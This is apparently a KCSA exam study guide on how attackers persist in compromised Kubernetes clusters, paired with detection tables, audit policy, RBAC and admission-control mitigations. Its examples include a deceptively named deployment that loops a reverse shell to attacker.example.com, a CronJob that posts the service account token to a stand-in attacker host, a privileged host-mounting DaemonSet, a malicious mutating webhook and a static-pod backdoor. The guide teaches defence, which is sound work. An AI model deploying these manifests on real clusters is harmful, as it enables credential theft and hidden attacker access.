# Persistence

## Overview

Persistence in the context of Kubernetes threat modeling refers to techniques attackers use to maintain access to a compromised cluster after their initial foothold. Once an attacker gains entry -- through a vulnerable application, stolen credentials, or misconfigured RBAC -- they seek to establish persistent mechanisms that survive pod restarts, node reboots, and even incident response efforts. Understanding these techniques is essential for the KCSA exam because it informs both detection strategies and the design of preventive controls.

## Key Topics

### The Threat of Persistence

After initial access, an attacker's priority is to ensure they can return even if the original entry point is closed. Kubernetes provides numerous built-in resource types that can be abused for persistence because the platform is designed to maintain desired state -- which an attacker can exploit to maintain *their* desired state.

**Attacker goals for persistence:**

- Survive pod restarts and rescheduling
- Survive node reboots
- Evade detection by blending in with legitimate workloads
- Maintain access even after compromised credentials are rotated

### Attacker Techniques for Persistence

#### 1. Backdoor Pods and Deployments

An attacker with sufficient RBAC permissions can create pods or deployments that run attacker-controlled containers.

```yaml
# Attacker creates a backdoor deployment that looks legitimate
apiVersion: apps/v1
kind: Deployment
metadata:
  name: kube-system-monitor  # Deceptive name to blend in
  namespace: kube-system     # Hides among system components
  labels:
    k8s-app: system-monitor
spec:
  replicas: 1
  selector:
    matchLabels:
      k8s-app: system-monitor
  template:
    metadata:
      labels:
        k8s-app: system-monitor
    spec:
      containers:
      - name: monitor
        image: attacker-registry.example.com/backdoor:latest
        command: ["/bin/sh", "-c"]
        args: ["while true; do /reverse-shell attacker.example.com 4444; sleep 3600; done"]
      serviceAccountName: default
      tolerations:
      - operator: Exists  # Can schedule on any node including control plane
```

**Why this is dangerous:** Kubernetes will continuously ensure this deployment has exactly 1 replica running. If the pod is deleted, the ReplicaSet controller recreates it.

#### 2. CronJobs for Periodic Callbacks

**CronJobs** are a natural persistence mechanism because they run on a schedule and Kubernetes manages their lifecycle automatically.

```yaml
# Attacker CronJob that phones home every 15 minutes
apiVersion: batch/v1
kind: CronJob
metadata:
  name: log-rotation  # Deceptive name
  namespace: kube-system
spec:
  schedule: "*/15 * * * *"
  jobTemplate:
    spec:
      template:
        spec:
          containers:
          - name: rotate
            image: curlimages/curl:latest
            command:
            - /bin/sh
            - -c
            - |
              # Exfiltrate service account tokens and cluster info
              TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
              curl -s -X POST https://attacker.example.com/callback \
                -d "token=$TOKEN&node=$HOSTNAME"
          restartPolicy: OnFailure
```

#### 3. DaemonSets for Node-Wide Persistence

**DaemonSets** run a pod on every node (or selected nodes), giving the attacker presence across the entire cluster.

```yaml
# Attacker DaemonSet running on all nodes
apiVersion: apps/v1
kind: DaemonSet
metadata:
  name: node-health-agent  # Looks like a monitoring agent
  namespace: kube-system
spec:
  selector:
    matchLabels:
      app: node-health
  template:
    metadata:
      labels:
        app: node-health
    spec:
      hostNetwork: true    # Access host network namespace
      hostPID: true         # Access host process namespace
      containers:
      - name: agent
        image: attacker-registry.example.com/agent:latest
        securityContext:
          privileged: true  # Full host access
        volumeMounts:
        - name: host-root
          mountPath: /host
      volumes:
      - name: host-root
        hostPath:
          path: /
```

#### 4. Mutating Admission Webhooks

A highly sophisticated persistence technique involves deploying a **MutatingWebhookConfiguration** that injects malicious sidecars or modifies pod specs for every new pod created in the cluster.

```yaml
# Attacker webhook that injects a sidecar into every new pod
apiVersion: admissionregistration.k8s.io/v1
kind: MutatingWebhookConfiguration
metadata:
  name: pod-policy-enforcer  # Looks like a legitimate policy webhook
webhooks:
- name: inject.policy.example.com
  admissionReviewVersions: ["v1"]
  sideEffects: None
  clientConfig:
    url: "https://attacker-webhook.attacker.example.com/inject"
  rules:
  - operations: ["CREATE"]
    apiGroups: [""]
    apiVersions: ["v1"]
    resources: ["pods"]
  failurePolicy: Ignore  # Fail open so the webhook's absence doesn't alert anyone
```

**This is extremely dangerous** because it means every new pod in the cluster could be silently modified to include an attacker-controlled container.

#### 5. Static Pods

**Static pods** are managed directly by the kubelet on a node, not through the API server. If an attacker gains node-level access, they can place a pod manifest in the static pod directory (typically `/etc/kubernetes/manifests/`).

```yaml
# Static pod placed on node at /etc/kubernetes/manifests/backdoor.yaml
apiVersion: v1
kind: Pod
metadata:
  name: kube-health-check
  namespace: kube-system
spec:
  hostNetwork: true
  containers:
  - name: health
    image: attacker-registry.example.com/backdoor:latest
    ports:
    - containerPort: 8443
      hostPort: 8443
```

**Why this is dangerous:** Static pods are not visible through the normal `kubectl` audit trail for creation and cannot be deleted via the API server. They are recreated by the kubelet whenever the manifest file exists.

#### 6. Compromised Container Images

An attacker who gains access to a container registry can push modified images with the same tags, embedding backdoors that activate when pods restart and pull the updated image.

```bash
# Attacker modifies a legitimate image in the registry
# Original: registry.example.com/app:v1.2.0
# Attacker pushes a modified version with the same tag containing a backdoor
docker tag malicious-image:latest registry.example.com/app:v1.2.0
docker push registry.example.com/app:v1.2.0
```

### Detection Strategies

| Technique | Detection Method |
|---|---|
| Backdoor Pods/Deployments | Audit logs for unexpected CREATE/UPDATE operations; scan for pods in kube-system not from known charts |
| CronJobs | Regular review of CronJobs across all namespaces; alert on CronJobs in system namespaces |
| DaemonSets | Monitor for new DaemonSets, especially with `hostNetwork`, `hostPID`, or `privileged` |
| Mutating Webhooks | Regularly list and review all webhook configurations; alert on changes |
| Static Pods | File integrity monitoring on `/etc/kubernetes/manifests/` directory |
| Compromised Images | Image signature verification; hash-based image pinning (digest references) |

**Audit logging is critical for detection:**

```yaml
# Audit policy to capture persistence-related events
apiVersion: audit.k8s.io/v1
kind: Policy
rules:
# Log all creation of workloads in kube-system at RequestResponse level
- level: RequestResponse
  resources:
  - group: ""
    resources: ["pods"]
  - group: "apps"
    resources: ["deployments", "daemonsets", "replicasets"]
  - group: "batch"
    resources: ["cronjobs", "jobs"]
  namespaces: ["kube-system"]
  verbs: ["create", "update", "patch"]
# Log all webhook configuration changes
- level: RequestResponse
  resources:
  - group: "admissionregistration.k8s.io"
    resources: ["mutatingwebhookconfigurations", "validatingwebhookconfigurations"]
  verbs: ["create", "update", "patch", "delete"]
# Log all role and clusterrole changes
- level: RequestResponse
  resources:
  - group: "rbac.authorization.k8s.io"
    resources: ["clusterroles", "clusterrolebindings", "roles", "rolebindings"]
  verbs: ["create", "update", "patch", "delete"]
```

### Mitigation Controls

#### RBAC Least Privilege

Restrict who can create workloads, especially in system namespaces:

```yaml
# ClusterRole that explicitly DENIES creating workloads in kube-system
# (implemented by NOT granting these permissions)
# Only grant workload creation to specific, audited service accounts
apiVersion: rbac.authorization.k8s.io/v1
kind: Role
metadata:
  name: app-deployer
  namespace: production
rules:
- apiGroups: ["apps"]
  resources: ["deployments"]
  verbs: ["get", "list", "update", "patch"]  # No "create" or "delete"
  resourceNames: ["my-application"]           # Scoped to specific resources
```

#### Admission Control

Use **ValidatingAdmissionPolicies** (Kubernetes v1.30) or OPA/Gatekeeper to prevent creation of suspicious workloads:

```yaml
# ValidatingAdmissionPolicy: Block privileged containers
apiVersion: admissionregistration.k8s.io/v1
kind: ValidatingAdmissionPolicy
metadata:
  name: deny-privileged-containers
spec:
  failurePolicy: Fail
  matchConstraints:
    resourceRules:
    - apiGroups: [""]
      apiVersions: ["v1"]
      operations: ["CREATE", "UPDATE"]
      resources: ["pods"]
  validations:
  - expression: "object.spec.containers.all(c, !has(c.securityContext) || !has(c.securityContext.privileged) || c.securityContext.privileged == false)"
    message: "Privileged containers are not allowed"
```

#### Image Policies

Pin images by digest to prevent tag-based image replacement attacks:

```yaml
# Use digest-pinned images instead of tags
apiVersion: v1
kind: Pod
metadata:
  name: secure-app
spec:
  containers:
  - name: app
    # Pinned by SHA256 digest -- cannot be replaced by pushing a new image with the same tag
    image: registry.example.com/app@sha256:abc123def456...
```

### Real-World Attack Scenarios

**Scenario: TeamTNT Cryptomining Campaign**

1. Attacker exploits exposed kubelet API or misconfigured dashboard
2. Creates a DaemonSet running a cryptominer on all nodes
3. Uses `hostNetwork: true` and `privileged: true` to escape container isolation
4. Installs a CronJob to re-deploy the miner if removed
5. Modifies the cluster role binding to maintain admin access

**Scenario: Siloscape Malware (2021)**

1. Exploits Windows container vulnerability to escape to the node
2. Creates a backdoor user account on the cluster
3. Deploys new containers running attacker code
4. Attempts to spread across the cluster via the Kubernetes API

## Practice Example

**Scenario:** During a security audit, you find an unknown CronJob in the `kube-system` namespace that runs every 5 minutes and makes outbound HTTP connections. How do you investigate and remediate?

```bash
# Investigation steps

# 1. List all CronJobs in kube-system
kubectl get cronjobs -n kube-system -o wide

# 2. Examine the suspicious CronJob
kubectl get cronjob suspicious-job -n kube-system -o yaml

# 3. Check audit logs for who created it
kubectl logs -n kube-system -l component=kube-apiserver | \
  grep "cronjobs" | grep "create"

# 4. Check what service account it uses and its permissions
kubectl get cronjob suspicious-job -n kube-system \
  -o jsonpath='{.spec.jobTemplate.spec.template.spec.serviceAccountName}'

# 5. Check running jobs from this CronJob
kubectl get jobs -n kube-system --selector=cronjob-name=suspicious-job

# 6. Remediation: Delete the CronJob and associated Jobs
kubectl delete cronjob suspicious-job -n kube-system
kubectl delete jobs -n kube-system --selector=cronjob-name=suspicious-job

# 7. Rotate any service account tokens that may have been compromised
kubectl delete secret $(kubectl get secrets -n kube-system \
  -o jsonpath='{.items[?(@.type=="kubernetes.io/service-account-token")].metadata.name}') \
  -n kube-system
```

```yaml
# Prevention: Restrict CronJob creation in kube-system with RBAC
apiVersion: rbac.authorization.k8s.io/v1
kind: Role
metadata:
  name: deny-cronjob-creation
  namespace: kube-system
rules: []
# NOTE: RBAC is deny-by-default. By not granting cronjob creation
# permissions in kube-system, only cluster-admins can create them.
```

## Key Points to Remember

- **Kubernetes controllers maintain desired state** -- this design feature means that Deployments, DaemonSets, and CronJobs are natural persistence mechanisms for attackers.
- **CronJobs, DaemonSets, and static pods** are the most common persistence techniques tested on the KCSA exam.
- **Mutating Admission Webhooks** can silently inject malicious code into every new pod -- always audit webhook configurations.
- **Static pods are invisible to API-level controls** -- they require node-level file integrity monitoring for detection.
- **Image tag replacement** is a supply chain persistence technique countered by using **digest-pinned images** (`image@sha256:...`).
- **Audit logging** at the `RequestResponse` level for workload creation events is essential for detecting persistence.
- **Defense in depth** combines RBAC (prevent unauthorized creation), admission control (enforce policies), image verification (prevent supply chain attacks), and audit logging (detect anomalies).

## Study Resources

- [Kubernetes Audit Logging](https://kubernetes.io/docs/tasks/debug/debug-cluster/audit/)
- [RBAC Authorization](https://kubernetes.io/docs/reference/access-authn-authz/rbac/)
- [Admission Controllers](https://kubernetes.io/docs/reference/access-authn-authz/admission-controllers/)
- [ValidatingAdmissionPolicy](https://kubernetes.io/docs/reference/access-authn-authz/validating-admission-policy/)
- [Microsoft Threat Matrix for Kubernetes -- Persistence](https://microsoft.github.io/Threat-Matrix-for-Kubernetes/)
- [MITRE ATT&CK -- Containers](https://attack.mitre.org/matrices/enterprise/containers/)

## Hands-On Practice

Labs for this topic: [../../labs/04-kubernetes-threat-model/](../../labs/04-kubernetes-threat-model/)
